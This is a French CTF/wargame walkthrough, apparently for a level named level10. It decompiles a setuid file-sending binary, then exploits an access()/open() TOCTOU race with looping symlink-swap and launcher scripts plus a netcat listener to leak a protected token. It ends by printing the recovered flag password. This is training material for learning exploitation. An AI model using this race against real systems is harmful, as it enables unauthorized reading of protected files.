```bash
ls
```

--> On a un fichier qui envoie un file a un host (visiblement) et un autre qui n'est pas readable par nous, s'appellant token.

On va copier le code sur notre machine afin de l'analyser avec Ghidra.

```bash
scp -P 4241 level10@localhost:/home/user/level10/level10 /home/kbaridon/goinfre
```


--> On ouvre ce fichier avec Ghidra, et on l'analyse automatiquement.
Nous avons donc un code "lisible".

Dans ce code, on peut confirmer que cela envoie un file a un port, le seul accessible etant `6969`. Le code prend 2 arguments, le premier etant le file a envoyer, le second etant l'host.
On remarque aussi que l'on ne peut envoyer que des files dont on a l'acces, grace a la fontion access.

On va donc tester en creeant un file accessible et en ecoutant le port 6969:

(On appellera ce terminal: terminal 1)

```bash
echo "getflag" > /tmp/test
```

(Sur un autre terminal aussi connecte en ssh :) (On l'appellera terminal 2)
```bash
nc -k -l 6969
```

(Sur encore un autre terminal connecte en ssh :) (On l'appellear terminal 3)
```bash
./level10 /tmp/test 127.0.0.1
```

--> Cela affiche bien le contenu de notre file. Il faut donc trouver un moyen de bypass la fonction access.

Apres recherche, on realise qu'il est possible d'utiliser une vulnerabilite `TOCTOU` (Time of check Time of use): L'idee est que access check un file auquel on a acces mais read un file auquel nous n'avons pas acces (race condition).

--> On va donc devoir faire 2 scritps: Un alternant un symlink entre un fichier auquel on a acces et un autre non, et un autre lancant en boucle notre executable.


Terminal 1:

```bash
cat << 'EOF' > /tmp/dummy.sh
while true; do
 ln -sf /tmp/dummy.sh /tmp/target
 ln -sf /home/user/level10/token /tmp/target
done
EOF
```

chmod 777 /tmp/dummy.sh

sh /tmp/dummy.sh

Terminal 2:

```bash
cat << 'EOF' > /tmp/launch.sh
while true; do
 /home/user/level10/level10 /tmp/target 127.0.0.1
done
EOF
```

Terminal 3:

```bash
nc -k -l 6969
```


Sur le terminal 2 : `sh /tmp/launch.sh`

--> Le mot de passe du flag10 devrait apparaitre.

```bash
On se connecte donc au flag10
su flag10
woupa2yuojeeaaed06riuj63c
getflag
```
--> On a enfin obtenu notre flag !